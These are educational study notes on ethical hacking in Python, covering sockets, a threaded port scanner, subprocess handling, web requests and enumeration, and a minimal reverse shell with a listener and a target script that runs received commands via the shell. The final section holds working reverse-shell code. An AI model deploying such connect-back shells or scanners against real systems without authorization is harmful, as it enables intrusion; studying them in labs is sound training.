# Ethical Hacking Python, Networking, and Automation Notes

This document contains comprehensive, easy-to-read notes on ethical hacking fundamentals implemented in Python, including network basics, sockets, port scanners, multithreading, process handling, web automation (`GET`, `POST`, subdomain enumeration, directory enumeration), and basic reverse shell programming.

---

## 1. Network Basics & Sockets

- **IP Address & Ports:** An IP address (e.g., [`192.168.1.1`]) acts as the house address on a network, while a port number (0–65535) acts as the specific door. Well-known ports include [`HTTP`] (80), [`HTTPS`] (443), and [`SSH`] (22).
- **TCP vs. UDP:**
  - **TCP (`socket.SOCK_STREAM`):** Connection-oriented, reliable, three-way handshake (`SYN`, [`SYN-ACK`], [`ACK`]). Used for web traffic, SSH, and file transfers.
  - **UDP (`socket.SOCK_DGRAM`):** Connectionless, fast, no delivery confirmation. Used for DNS, streaming, and gaming.
- **ICMP & Ping:** ICMP protocols send status messages. [`subprocess`] is used to execute system ping commands safely.

### Socket Programming Example
```python
import socket

# TCP Client/Server socket setup
def start_tcp_socket():
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect(("127.0.0.1", 9000))
    client.send(b"Hello server")
    response = client.recv(1024).decode()
    client.close()
```

---

## 2. Port Scanner & Multithreading

- **Port Scanner:** Iterates through ports, attempting a connection (`connect_ex`). If the return code is `0`, the port is open, revealing running services.
- **Threading (`concurrent.futures.ThreadPoolExecutor` / [`threading.Thread`]):** Scans multiple ports or hosts concurrently, reducing scan times from minutes to seconds.

### Port Scanner with Threading
```python
import socket
from concurrent.futures import ThreadPoolExecutor

target = "127.0.0.1"

def scan_port(port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(0.5)
    result = s.connect_ex((target, port))
    s.close()
    return port if result == 0 else None

def run_port_scanner():
    with ThreadPoolExecutor(max_workers=50) as pool:
        open_ports = [p for p in pool.map(scan_port, range(1, 1025)) if p]
    print("Open ports:", open_ports)
```

---

## 3. Process Handling

- **Subprocess Module (`subprocess.run`):** Allows Python scripts to execute system binaries (like [`ping`], [`nmap`], or [`hostname`]), capture output streams securely using argument lists, and handle timeouts.

### Process Handling Example
```python
import subprocess

def run_system_command():
    result = subprocess.run(["hostname"], capture_output=True, text=True, timeout=5)
    print("Output:", result.stdout.strip())
    print("Exit Code:", result.returncode)
```

---

## 4. Web Basics & Automation

- **[`GET`] & [`POST`]:** [`GET`] requests server resources without changing state; [`POST`] transmits form data (e.g., login credentials) to the server.
- **Subdomain & Directory Enumeration:** Automatically brute-forcing hidden web endpoints or subdomains (`admin`, [`backup`], [`uploads`]) using wordlists and [`requests`].

### Web Automation Example
```python
import requests

def test_web_requests():
    # GET request
    r_get = requests.get("https://httpbin.org/get", params={"test": "query"}, timeout=5)
    print("GET Status:", r_get.status_code)

    # POST request
    r_post = requests.post("https://httpbin.org/post", data={"user": "admin"}, timeout=5)
    print("POST Response:", r_post.json()["form"])
```

---

## 5. Basic Reverse Shell Programming

- **Reverse Shell Concept:** Unlike normal connections where an administrator connects to a target, a reverse shell forces the target machine to initiate an outbound connection back to the attacker's listening server, bypassing standard inbound firewall restrictions.
- **Components:**
  1. [`listener.py`]: Listens on a designated port for incoming target connections and issues interactive shell commands.
  2. [`target.py`]: Connects back to the listener, receives commands, executes them via [`subprocess`], and returns output.

### Listener Code Snippet
```python
import socket

def start_listener():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("0.0.0.0", 4444))
    s.listen(1)
    print("Listening for incoming target connection...")
    conn, addr = s.accept()
    print("Connected by:", addr)
    conn.close()
    s.close()
```

### Target Code Snippet
```python
import socket
import subprocess

def start_target_shell():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("127.0.0.1", 4444))
    cmd = s.recv(1024).decode()
    if cmd:
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        s.send((res.stdout + res.stderr).encode())
    s.close()
```

---
*Disclaimer: All network scanning, enumeration, and shell scripts must strictly be executed on authorized lab environments (such as localhost, virtual machines, or legal platforms like Hack The Box and TryHackMe).*
